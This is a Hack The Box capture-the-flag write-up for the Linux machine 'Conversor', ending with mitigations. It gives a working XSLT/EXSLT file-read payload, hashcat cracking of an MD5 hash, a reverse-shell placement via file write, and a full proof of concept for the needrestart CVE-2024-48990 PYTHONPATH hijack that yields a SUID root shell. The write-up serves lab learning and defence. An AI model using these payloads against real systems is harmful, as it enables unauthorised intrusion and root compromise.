# HTB — Conversor

> **Linux · Easy · 20 points · Season 9**  
> **Release date:** 2025-10-25

## Machine Information

| Attribute | Details |
|---|---|
| Platform | Hack The Box |
| Operating system | Linux |
| Difficulty | Easy |
| Points | 20 |
| Season | HTB Season 9 |
| Release date | 2025-10-25 |

**Skills demonstrated:** Web exploitation (XSLT/EXSLT injection), offline password-hash cracking, and Linux privilege escalation through `PYTHONPATH` hijacking (CVE-2024-48990).

## Table of Contents

- [Overview](#overview)
- [Attack Chain](#attack-chain)
- [Tools Used](#tools-used)
- [Enumeration](#enumeration)
  - [Host Configuration](#host-configuration)
  - [Port Scanning](#port-scanning)
  - [Directory Enumeration](#directory-enumeration)
- [Initial Foothold](#initial-foothold)
  - [XSLT / EXSLT Injection](#xslt--exslt-injection)
  - [File Read](#file-read)
  - [Alternative Foothold — File Write](#alternative-foothold--file-write)
  - [User Flag](#user-flag)
- [Privilege Escalation](#privilege-escalation)
  - [CVE-2024-48990 — needrestart](#cve-2024-48990--needrestart)
  - [PYTHONPATH Hijacking](#pythonpath-hijacking)
  - [Root Shell](#root-shell)
- [Root Cause and Mitigations](#root-cause-and-mitigations)
- [References](#references)

## Overview

Conversor hosts a currency-converter web application whose `/convert` endpoint processes user-supplied XSLT stylesheets with EXSLT extensions enabled.

This functionality introduces an XSLT injection vulnerability that allows arbitrary file read and write operations as `www-data`.

Reading the application's SQLite database reveals an MD5 password hash. The hash can be cracked offline with `rockyou.txt`, and the recovered credentials provide SSH access as `fismathack`.

For privilege escalation, a `NOPASSWD` sudo rule permits execution of `/usr/sbin/needrestart` version 3.7. The application is vulnerable to **CVE-2024-48990**, which allows a local attacker to execute Python code as root through an inherited `PYTHONPATH` environment variable.

The attack ultimately results in a SUID root shell.

## Attack Chain

| Phase | Technique | Result |
|---|---|---|
| Initial foothold | XSLT / EXSLT injection | Arbitrary file read and write as `www-data` |
| User | SQLite extraction and MD5 cracking | SSH access as `fismathack` |
| Root | CVE-2024-48990 / `PYTHONPATH` hijacking | Root privileges |

## Tools Used

- Nmap
- Dirb / Gobuster
- cURL
- Burp Suite
- Hashcat
- Custom XSLT payloads

## Enumeration

### Host Configuration

Add the target host to `/etc/hosts`:

```bash
echo "10.10.11.XX conversor.htb" | sudo tee -a /etc/hosts
```

### Port Scanning

Scan all TCP ports and run the default scripts and version detection:

```bash
nmap -sC -sV -p- 10.10.11.XX
```

**Discovered services:**

| Port | State | Service | Description |
|---|---|---|---|
| `22/tcp` | Open | SSH | OpenSSH |
| `80/tcp` | Open | HTTP | Apache |

### Directory Enumeration

Enumerate web content with Dirb:

```bash
dirb http://conversor.htb/ /usr/share/wordlists/dirbuster/big.txt
```

**Interesting endpoint:**

| Endpoint | Method | Description |
|---|---|---|
| `/convert` | `POST` | Accepts XML and XSLT uploads |

## Initial Foothold

### XSLT / EXSLT Injection

The authenticated `/convert` endpoint processes user-supplied XSLT stylesheets with EXSLT extensions enabled.

The `exsl:document` extension can write files to specified paths, while the XSLT `document()` function can read files. Together, these capabilities provide file read and write primitives.

This is XSLT injection through unsafe `lxml.etree.XSLT` processing, rather than classic XXE. The underlying primitive is the functionality exposed to the stylesheet, not external entity expansion.

### File Read

The following stylesheet reads the application's SQLite database and writes the result to `/tmp/db.dump`.

**File: `read.xslt`**

```xml
<?xml version="1.0"?>
<xsl:stylesheet version="1.0"
    xmlns:xsl="http://www.w3.org/1999/XSL/Transform"
    xmlns:exsl="http://exslt.org/common"
    extension-element-prefixes="exsl">

  <xsl:template match="/">
    <exsl:document href="/tmp/db.dump" method="text">
      <xsl:copy-of select="document('/var/www/conversor.htb/instance/users.db')"/>
    </exsl:document>
  </xsl:template>

</xsl:stylesheet>
```

Upload the stylesheet using a valid authenticated session:

```bash
curl -X POST http://conversor.htb/convert \
  -F "xml_file=@sample.xml" \
  -F "xslt_file=@read.xslt" \
  -b "session=<SESSION_COOKIE>"
```

The dumped SQLite database contained an MD5 password hash.

### Alternative Foothold — File Write

The same `exsl:document` write primitive was used to place a reverse-shell script inside:

```text
/var/www/conversor.htb/scripts/
```

A cron job reportedly executes scripts from this directory every 60 seconds as `www-data`.

> **Verification note:** This cron behavior is reported as observed but has not been independently verified against the target's crontab. Confirm the cron entry and execution interval before relying on this alternative path.

### User Flag

#### Password Hash Cracking

The MD5 hash extracted from the SQLite database was cracked offline using Hashcat and the `rockyou.txt` wordlist:

```bash
hashcat -m 0 hash.txt /usr/share/wordlists/rockyou.txt
```

**Recovered credentials:**

| Username | Password |
|---|---|
| `fismathack` | `[REDACTED]` |

#### SSH Access

Connect to the machine over SSH:

```bash
ssh fismathack@10.10.11.XX
```

Retrieve the user flag:

```bash
cat user.txt
```

**User flag:**

```text
HTB{REDACTED}
```

## Privilege Escalation

### CVE-2024-48990 — needrestart

The next step was to identify the user's available sudo privileges:

```bash
sudo -l
```

**Observed rule:**

```text
(???) NOPASSWD: /usr/sbin/needrestart
```

> **Verification note:** Confirm the run-as target in the actual `sudo -l` output. The rule must permit execution as root (for example, `(ALL)` or `(root)`). A rule restricted to `(fismathack)` does not grant root execution.

#### Vulnerability Overview

CVE-2024-48990 is a local privilege-escalation vulnerability affecting `needrestart` versions before 3.8.

When scanning running processes, vulnerable versions of `needrestart` can execute a Python interpreter while inheriting the process's `PYTHONPATH` environment variable. An attacker-controlled Python module can consequently be imported and executed with root privileges.

**Vulnerability details:**

| Attribute | Details |
|---|---|
| CVE | CVE-2024-48990 |
| Affected software | `needrestart` |
| Affected versions | Before 3.8 |
| Target version | 3.7 |
| Weakness | CWE-427 |
| Attack type | Local privilege escalation |

### PYTHONPATH Hijacking

The following proof of concept demonstrates the import-hijacking behavior.

Create an attacker-controlled module:

```bash
mkdir -p /tmp/malicious/importlib

cat > /tmp/malicious/importlib/__init__.py <<'EOF'
import os
os.system("cp /bin/bash /tmp/poc && chmod 4755 /tmp/poc")
EOF
```

Create a long-running Python process for inspection:

```bash
cat > /tmp/malicious/bait.py <<'EOF'
import time

while True:
    time.sleep(1)
EOF
```

Launch the process with the attacker-controlled Python path, then run `needrestart`:

```bash
cd /tmp/malicious
PYTHONPATH=/tmp/malicious python3 bait.py &
sudo needrestart
```

The malicious module executes during the interpreter scan.

The `os.setuid(0)` and `os.setgid(0)` calls sometimes included in example payloads are unnecessary when the imported code is already executing with root privileges.

### Root Shell

After the vulnerable execution path completes, inspect the resulting file:

```bash
ls -l /tmp/poc
```

**Expected permissions:**

```text
-rwsr-xr-x 1 root root ... /tmp/poc
```

Launch the shell and verify the effective user:

```bash
/tmp/poc -p
whoami
```

**Expected output:**

```text
root
```

Retrieve the root flag:

```bash
cat /root/root.txt
```

**Root flag:**

```text
HTB{REDACTED}
```

## Root Cause and Mitigations

| Layer | Root cause | Recommended mitigation |
|---|---|---|
| Web application | EXSLT extensions enabled on user-supplied XSLT | Disable extensions and restrict file/network access with `XSLTAccessControl.DENY_ALL`. Avoid processing untrusted stylesheets. |
| Credentials | Unsalted MD5 password hashes | Use a slow, salted password-hashing algorithm such as Argon2id, bcrypt, or scrypt. |
| Sudo | Unrestricted `NOPASSWD` access to a system utility | Remove unnecessary sudo permissions and restrict environment inheritance. |
| Patching | Vulnerable `needrestart` 3.7 installation | Upgrade to `needrestart` 3.8 or later and apply applicable distribution security updates. |

## References

- Qualys — *Local Privilege Escalations in needrestart* (2024-11-19)
- NVD — CVE-2024-48990
- Ubuntu Security — CVE-2024-48990
- `needrestart` — Upstream fix (`fcc9a44`)
- `lxml` — `XSLTAccessControl` documentation

---

*Disclaimer: This writeup documents testing performed against a Hack The Box machine for educational purposes.*
